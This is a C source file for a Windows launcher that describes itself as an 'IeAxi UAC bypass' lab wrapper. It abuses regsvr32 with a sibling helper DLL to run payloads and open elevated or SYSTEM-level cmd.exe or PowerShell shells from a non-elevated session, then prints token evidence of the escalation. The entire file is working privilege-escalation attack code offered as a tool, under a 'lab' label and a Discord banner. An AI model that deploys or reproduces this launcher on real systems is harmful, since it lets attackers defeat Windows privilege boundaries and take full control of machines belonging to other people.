#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#define LAB_HELPER_NAME L"elevate_helper_lab.dll"
#define LAB_POC_PAYLOAD L"payload_token_probe.exe"
#define LAB_SHELL_PAYLOAD L"payload_shell_probe.exe"
#define LAB_PS_PAYLOAD L"payload_ps_probe.exe"
#define LAB_SYSTEM_POC_PAYLOAD L"payload_system_poc.exe"
#define LAB_SYSTEM_SHELL_PAYLOAD L"payload_system_shell.exe"
#define LAB_SYSTEM_PS_PAYLOAD L"payload_system_ps.exe"

#define LAB_POC_RESULT L"C:\\Users\\Public\\ieaxi_token_probe.txt"
#define LAB_SHELL_RESULT L"C:\\Users\\Public\\ieaxi_shell_probe.txt"
#define LAB_PS_RESULT L"C:\\Users\\Public\\ieaxi_ps_probe.txt"
#define LAB_SYSTEM_POC_RESULT L"C:\\Users\\Public\\ieaxi_system_probe.txt"
#define LAB_SYSTEM_SHELL_RESULT L"C:\\Users\\Public\\ieaxi_system_shell_probe.txt"
#define LAB_SYSTEM_PS_RESULT L"C:\\Users\\Public\\ieaxi_system_ps_probe.txt"
#define LAB_TITLE_FILE L"C:\\Users\\Public\\ieaxi_lab_title.txt"
#define LAB_DEBUG_LOG L"elevate_debug.txt"
#define LAB_DEFAULT_TITLE L"FOR THE CHURCH <3"
#define LAB_MAX_TITLE_CHARS 128

typedef enum _MODE_KIND {
    MODE_ADMIN_POC,
    MODE_INTERACTIVE,
    MODE_SYSTEM_POC,
    MODE_SYSTEM_INTERACTIVE
} MODE_KIND;

typedef struct _MODE_CONFIG {
    LPCWSTR option;
    LPCWSTR payloadName;
    LPCWSTR resultPath;
    LPCWSTR description;
    MODE_KIND kind;
    BOOL allowTitle;
} MODE_CONFIG;

static const MODE_CONFIG modes[] = {
    { L"--poc", LAB_POC_PAYLOAD, LAB_POC_RESULT,
        L"fixed elevated-token proof", MODE_ADMIN_POC, FALSE },
    { L"--shell", LAB_SHELL_PAYLOAD, LAB_SHELL_RESULT,
        L"fixed elevated cmd.exe", MODE_INTERACTIVE, TRUE },
    { L"--ps", LAB_PS_PAYLOAD, LAB_PS_RESULT,
        L"fixed elevated Windows PowerShell", MODE_INTERACTIVE, TRUE },
    { L"--system-poc", LAB_SYSTEM_POC_PAYLOAD, LAB_SYSTEM_POC_RESULT,
        L"fixed SYSTEM-token proof", MODE_SYSTEM_POC, FALSE },
    { L"--system-shell", LAB_SYSTEM_SHELL_PAYLOAD, LAB_SYSTEM_SHELL_RESULT,
        L"fixed SYSTEM cmd.exe", MODE_SYSTEM_INTERACTIVE, TRUE },
    { L"--system-ps", LAB_SYSTEM_PS_PAYLOAD, LAB_SYSTEM_PS_RESULT,
        L"fixed SYSTEM Windows PowerShell", MODE_SYSTEM_INTERACTIVE, TRUE }
};

static const WCHAR labBanner[] =
    L"\n"
    L"                                                            ░██\n"
    L"                                                            ░██\n"
    L"░████████  ░██░████  ░███████  ░██    ░██ ░██    ░██  ░████████  ░███████  ░█████████████\n"
    L"░██    ░██ ░███     ░██    ░██  ░██  ░██  ░██    ░██ ░██    ░██ ░██    ░██ ░██   ░██   ░██\n"
    L"░██    ░██ ░██      ░██    ░██   ░█████   ░██    ░██ ░██    ░██ ░██    ░██ ░██   ░██   ░██\n"
    L"░███   ░██ ░██      ░██    ░██  ░██  ░██  ░██   ░███ ░██   ░███ ░██    ░██ ░██   ░██   ░██\n"
    L"░██░█████  ░██       ░███████  ░██    ░██  ░█████░██  ░█████░██  ░███████  ░██   ░██   ░██\n"
    L"░██                                              ░██\n"
    L"░██                                        ░███████\n"
    L"\n"
    L"                              [proxydom on Discord]\n\n";

static void print_banner(void) {
    HANDLE output = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD consoleMode;
    DWORD written;
    DWORD characters = (DWORD)(sizeof(labBanner) / sizeof(labBanner[0]) - 1);

    fflush(stdout);
    if (output != INVALID_HANDLE_VALUE && GetConsoleMode(output, &consoleMode)) {
        WriteConsoleW(output, labBanner, characters, &written, NULL);
        return;
    }
    if (output != INVALID_HANDLE_VALUE) {
        int needed = WideCharToMultiByte(CP_UTF8, 0, labBanner,
            (int)characters, NULL, 0, NULL, NULL);
        if (needed > 0) {
            char *utf8 = (char *)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)needed);
            if (utf8) {
                int converted = WideCharToMultiByte(CP_UTF8, 0, labBanner,
                    (int)characters, utf8, needed, NULL, NULL);
                if (converted > 0)
                    WriteFile(output, utf8, (DWORD)converted, &written, NULL);
                HeapFree(GetProcessHeap(), 0, utf8);
            }
        }
    }
}

static void print_usage(LPCWSTR program) {
    printf("IeAxi UAC bypass standalone lab wrapper\n\n");
    printf("Usage: %ls MODE [--verbose] [--title \"text\"]\n\n", program);
    printf("  --poc    Print the resulting token and Admin: YES/NO\n");
    printf("  --shell  Open a fixed elevated cmd.exe\n");
    printf("  --ps     Open a fixed elevated Windows PowerShell\n");
    printf("  --system-poc    Print the resulting SYSTEM token\n");
    printf("  --system-shell  Open a fixed SYSTEM cmd.exe\n");
    printf("  --system-ps     Open a fixed SYSTEM Windows PowerShell\n");
    printf("  --verbose  Stream the helper debug log in execution order\n");
    printf("  --title    Set an interactive shell window title\n\n");
    printf("Default title: %ls\n", LAB_DEFAULT_TITLE);
    printf("All DLLs and payloads are local, fixed-name sibling files.\n");
}

static BOOL sibling_path(LPCWSTR name, LPWSTR output, DWORD outputCount) {
    DWORD length = GetModuleFileNameW(NULL, output, outputCount);
    WCHAR *slash;
    SIZE_T nameLength;

    if (!length || length >= outputCount)
        return FALSE;
    slash = wcsrchr(output, L'\\');
    if (!slash)
        return FALSE;
    slash[1] = L'\0';
    nameLength = wcslen(name);
    if ((SIZE_T)(slash + 1 - output) + nameLength + 1 > outputCount)
        return FALSE;
    wcscat(output, name);
    return TRUE;
}

static BOOL regular_file_exists(LPCWSTR path) {
    DWORD attributes = GetFileAttributesW(path);
    return attributes != INVALID_FILE_ATTRIBUTES &&
        !(attributes & FILE_ATTRIBUTE_DIRECTORY);
}

static BOOL remove_old_result(LPCWSTR path) {
    if (!regular_file_exists(path))
        return TRUE;
    if (!DeleteFileW(path))
        return FALSE;
    return !regular_file_exists(path);
}

static BOOL debug_log_path(LPWSTR output, DWORD outputCount) {
    DWORD length = GetTempPathW(outputCount, output);
    SIZE_T nameLength = wcslen(LAB_DEBUG_LOG);

    if (!length || length >= outputCount)
        return FALSE;
    if ((SIZE_T)length + nameLength + 1 > outputCount)
        return FALSE;
    wcscat(output, LAB_DEBUG_LOG);
    return TRUE;
}

static BOOL reset_debug_log(LPCWSTR path) {
    HANDLE file = CreateFileW(path, GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return FALSE;
    CloseHandle(file);
    return TRUE;
}

static BOOL valid_title(LPCWSTR title) {
    SIZE_T length;
    SIZE_T index;

    if (!title)
        return TRUE;
    length = wcslen(title);
    if (!length || length > LAB_MAX_TITLE_CHARS)
        return FALSE;
    for (index = 0; index < length; index++) {
        if (title[index] < 0x20 || title[index] == 0x7f)
            return FALSE;
    }
    return TRUE;
}

static BOOL write_title_file(LPCWSTR title) {
    HANDLE file;
    DWORD bytes;
    DWORD written = 0;

    file = CreateFileW(LAB_TITLE_FILE, GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return FALSE;
    bytes = (DWORD)(wcslen(title) * sizeof(WCHAR));
    if (bytes && (!WriteFile(file, title, bytes, &written, NULL) ||
            written != bytes)) {
        CloseHandle(file);
        return FALSE;
    }
    CloseHandle(file);
    return TRUE;
}

static DWORD current_integrity_rid(void) {
    HANDLE token = NULL;
    DWORD needed = 0;
    DWORD integrityRid = 0;
    BYTE *buffer = NULL;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return 0;
    GetTokenInformation(token, TokenIntegrityLevel, NULL, 0, &needed);
    if (needed) {
        buffer = (BYTE *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, needed);
        if (buffer && GetTokenInformation(token, TokenIntegrityLevel,
                buffer, needed, &needed)) {
            TOKEN_MANDATORY_LABEL *label = (TOKEN_MANDATORY_LABEL *)buffer;
            UCHAR count = *GetSidSubAuthorityCount(label->Label.Sid);
            integrityRid = *GetSidSubAuthority(label->Label.Sid, count - 1);
        }
    }
    if (buffer)
        HeapFree(GetProcessHeap(), 0, buffer);
    CloseHandle(token);
    return integrityRid;
}

static void print_log_delta(LPCWSTR path, ULONGLONG *offset) {
    HANDLE file;
    LARGE_INTEGER position;
    char buffer[4096];
    DWORD read;

    file = CreateFileW(path, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    position.QuadPart = (LONGLONG)*offset;
    if (SetFilePointerEx(file, position, NULL, FILE_BEGIN)) {
        while (ReadFile(file, buffer, sizeof(buffer), &read, NULL) && read) {
            fwrite(buffer, 1, read, stdout);
            *offset += read;
        }
        fflush(stdout);
    }
    CloseHandle(file);
}

static BOOL run_regsvr32(LPCWSTR helperPath, LPCWSTR payloadPath,
        LPCWSTR debugLogPath, BOOL verbose, ULONGLONG *logOffset,
        DWORD *exitCode) {
    WCHAR systemDirectory[MAX_PATH];
    WCHAR regsvr32Path[MAX_PATH];
    WCHAR commandLine[MAX_PATH * 4];
    STARTUPINFOW startup;
    PROCESS_INFORMATION process;
    DWORD waitResult;
    DWORD failure = ERROR_SUCCESS;
    ULONGLONG deadline;

    if (!GetSystemDirectoryW(systemDirectory, MAX_PATH))
        return FALSE;
    if (swprintf(regsvr32Path, MAX_PATH, L"%ls\\regsvr32.exe",
            systemDirectory) < 0)
        return FALSE;
    if (swprintf(commandLine, MAX_PATH * 4,
            L"\"%ls\" /s /n /i:\"%ls\" \"%ls\"",
            regsvr32Path, payloadPath, helperPath) < 0)
        return FALSE;

    ZeroMemory(&startup, sizeof(startup));
    ZeroMemory(&process, sizeof(process));
    startup.cb = sizeof(startup);
    if (!CreateProcessW(regsvr32Path, commandLine, NULL, NULL, FALSE,
            CREATE_NO_WINDOW, NULL, NULL, &startup, &process))
        return FALSE;

    if (verbose) {
        printf("\n--- helper progress ---\n");
        fflush(stdout);
    }
    deadline = GetTickCount64() + 30000;
    for (;;) {
        waitResult = WaitForSingleObject(process.hProcess, 100);
        if (verbose)
            print_log_delta(debugLogPath, logOffset);
        if (waitResult == WAIT_OBJECT_0)
            break;
        if (waitResult == WAIT_FAILED) {
            failure = GetLastError();
            break;
        }
        if (GetTickCount64() >= deadline) {
            failure = ERROR_TIMEOUT;
            TerminateProcess(process.hProcess, ERROR_TIMEOUT);
            WaitForSingleObject(process.hProcess, 1000);
            break;
        }
    }
    if (verbose)
        print_log_delta(debugLogPath, logOffset);
    if (!failure)
        GetExitCodeProcess(process.hProcess, exitCode);
    else
        *exitCode = STILL_ACTIVE;
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    if (failure)
        SetLastError(failure);
    return failure == ERROR_SUCCESS;
}

static char *read_result(LPCWSTR path, DWORD *length) {
    HANDLE file;
    LARGE_INTEGER size;
    char *buffer;
    DWORD read = 0;

    file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return NULL;
    if (!GetFileSizeEx(file, &size) || size.QuadPart < 0 ||
            size.QuadPart > 1024 * 1024) {
        CloseHandle(file);
        return NULL;
    }
    buffer = (char *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
        (SIZE_T)size.QuadPart + 1);
    if (!buffer) {
        CloseHandle(file);
        return NULL;
    }
    if (!ReadFile(file, buffer, (DWORD)size.QuadPart, &read, NULL)) {
        HeapFree(GetProcessHeap(), 0, buffer);
        CloseHandle(file);
        return NULL;
    }
    CloseHandle(file);
    buffer[read] = '\0';
    *length = read;
    return buffer;
}

static BOOL wait_for_result(LPCWSTR path, LPCWSTR debugLogPath, BOOL verbose,
        ULONGLONG *logOffset) {
    DWORD attempt;
    for (attempt = 0; attempt < 100; attempt++) {
        if (verbose)
            print_log_delta(debugLogPath, logOffset);
        if (regular_file_exists(path)) {
            Sleep(200);
            if (verbose)
                print_log_delta(debugLogPath, logOffset);
            return TRUE;
        }
        Sleep(100);
    }
    return FALSE;
}

static void summarize_poc(const char *result) {
    const char *integrityText = strstr(result, "IntegrityRid=");
    const char *adminText = strstr(result, "AdministratorsAttributes=0x");
    const char *elevationText = strstr(result, "ElevationType=");
    unsigned long integrityRid = integrityText ?
        strtoul(integrityText + strlen("IntegrityRid="), NULL, 10) : 0;
    unsigned long adminAttributes = adminText ?
        strtoul(adminText + strlen("AdministratorsAttributes=0x"), NULL, 16) : 0;
    unsigned long elevationType = elevationText ?
        strtoul(elevationText + strlen("ElevationType="), NULL, 10) : 0;
    BOOL admin = integrityRid >= SECURITY_MANDATORY_HIGH_RID &&
        (adminAttributes & SE_GROUP_ENABLED) != 0 &&
        elevationType == TokenElevationTypeFull;

    printf("\nAdmin: %s\n", admin ? "YES" : "NO");
    printf("Boundary: %s\n", admin ? "MEDIUM_TO_HIGH" : "NOT_PROVEN");
}

static void summarize_system_poc(const char *result) {
    const char *integrityText = strstr(result, "IntegrityRid=");
    const char *systemText = strstr(result, "SystemSid=YES");
    unsigned long integrityRid = integrityText ?
        strtoul(integrityText + strlen("IntegrityRid="), NULL, 10) : 0;
    BOOL system = systemText != NULL &&
        integrityRid >= SECURITY_MANDATORY_SYSTEM_RID;

    printf("\nSystem: %s\n", system ? "YES" : "NO");
    printf("Boundary: %s\n", system ? "MEDIUM_TO_SYSTEM" : "NOT_PROVEN");
}

int wmain(int argc, wchar_t **argv) {
    const MODE_CONFIG *mode = NULL;
    LPCWSTR title = LAB_DEFAULT_TITLE;
    WCHAR helperPath[MAX_PATH];
    WCHAR payloadPath[MAX_PATH];
    WCHAR debugLogPath[MAX_PATH];
    DWORD callerIntegrity;
    DWORD exitCode = 0;
    DWORD resultLength = 0;
    char *result;
    SIZE_T index;
    int argument;
    BOOL verbose = FALSE;
    BOOL titleSpecified = FALSE;
    ULONGLONG logOffset = 0;

    if (argc < 2) {
        print_usage(argv[0]);
        return 2;
    }
    for (argument = 1; argument < argc; argument++) {
        if (!_wcsicmp(argv[argument], L"--help") ||
                !_wcsicmp(argv[argument], L"-h")) {
            print_usage(argv[0]);
            return 0;
        }
        if (!_wcsicmp(argv[argument], L"--verbose")) {
            if (verbose) {
                fprintf(stderr, "Duplicate option: --verbose\n");
                return 2;
            }
            verbose = TRUE;
            continue;
        }
        if (!_wcsicmp(argv[argument], L"--title")) {
            if (titleSpecified || argument + 1 >= argc) {
                fprintf(stderr, "--title requires one non-empty value.\n");
                return 2;
            }
            title = argv[++argument];
            titleSpecified = TRUE;
            continue;
        }
        for (index = 0; index < sizeof(modes) / sizeof(modes[0]); index++) {
            if (!_wcsicmp(argv[argument], modes[index].option)) {
                if (mode) {
                    fprintf(stderr, "Specify exactly one mode.\n");
                    return 2;
                }
                mode = &modes[index];
                break;
            }
        }
        if (index == sizeof(modes) / sizeof(modes[0])) {
            fprintf(stderr, "Unknown option: %ls\n\n", argv[argument]);
            print_usage(argv[0]);
            return 2;
        }
    }
    if (!mode) {
        fprintf(stderr, "A mode is required.\n\n");
        print_usage(argv[0]);
        return 2;
    }
    if (titleSpecified && !mode->allowTitle) {
        fprintf(stderr, "--title is valid only with an interactive shell "
            "mode.\n");
        return 2;
    }
    if (!valid_title(title)) {
        fprintf(stderr, "--title must contain 1-%u printable characters.\n",
            LAB_MAX_TITLE_CHARS);
        return 2;
    }

    callerIntegrity = current_integrity_rid();
    printf("IeAxi UAC bypass standalone lab wrapper\n");
    printf("Mode: %ls (%ls)\n", mode->option, mode->description);
    printf("Caller integrity RID: %lu\n", callerIntegrity);
    fflush(stdout);
    if (!callerIntegrity) {
        fprintf(stderr, "Refusing: the caller integrity level could not be "
            "determined.\n");
        return 3;
    }
    if (callerIntegrity >= SECURITY_MANDATORY_HIGH_RID) {
        fprintf(stderr, "Refusing: caller is already High integrity; "
            "run from a non-elevated interactive terminal.\n");
        return 3;
    }

    if (!sibling_path(LAB_HELPER_NAME, helperPath, MAX_PATH) ||
            !sibling_path(mode->payloadName, payloadPath, MAX_PATH) ||
            !debug_log_path(debugLogPath, MAX_PATH)) {
        fprintf(stderr, "Could not resolve bundle paths.\n");
        return 4;
    }
    if (!regular_file_exists(helperPath)) {
        fprintf(stderr, "Missing helper: %ls\n", helperPath);
        return 5;
    }
    if (!regular_file_exists(payloadPath)) {
        fprintf(stderr, "Missing payload: %ls\n", payloadPath);
        return 6;
    }
    if (mode->allowTitle && !write_title_file(title)) {
        fprintf(stderr, "Could not write the fixed title data file (Win32 "
            "error %lu).\n", GetLastError());
        return 7;
    }

    if (!remove_old_result(mode->resultPath)) {
        fprintf(stderr, "Could not remove stale result: %ls (Win32 error "
            "%lu).\n", mode->resultPath, GetLastError());
        return 7;
    }
    if (!reset_debug_log(debugLogPath)) {
        fprintf(stderr, "Could not reset helper log: %ls (Win32 error %lu).\n",
            debugLogPath, GetLastError());
        return 7;
    }
    printf("Running fixed %ls payload%s.\n", mode->option,
        verbose ? " with verbose helper output" : "");
    if (mode->allowTitle)
        printf("Window title: %ls\n", title);
    fflush(stdout);
    if (!run_regsvr32(helperPath, payloadPath, debugLogPath, verbose,
            &logOffset, &exitCode)) {
        fprintf(stderr, "regsvr32 failed or timed out (Win32 error %lu).\n",
            GetLastError());
        return 7;
    }
    if (!wait_for_result(mode->resultPath, debugLogPath, verbose, &logOffset)) {
        fprintf(stderr, "No result file: %ls\n", mode->resultPath);
        return 8;
    }
    if (verbose) {
        printf("--- helper complete (exit code %lu) ---\n", exitCode);
        print_banner();
    }

    result = read_result(mode->resultPath, &resultLength);
    if (!result) {
        fprintf(stderr, "Could not read result file: %ls\n", mode->resultPath);
        return 9;
    }
    printf("\n--- elevated payload evidence ---\n");
    fwrite(result, 1, resultLength, stdout);
    if (resultLength && result[resultLength - 1] != '\n')
        printf("\n");
    if (mode->kind == MODE_ADMIN_POC)
        summarize_poc(result);
    else if (mode->kind == MODE_SYSTEM_POC)
        summarize_system_poc(result);
    HeapFree(GetProcessHeap(), 0, result);
    return 0;
}
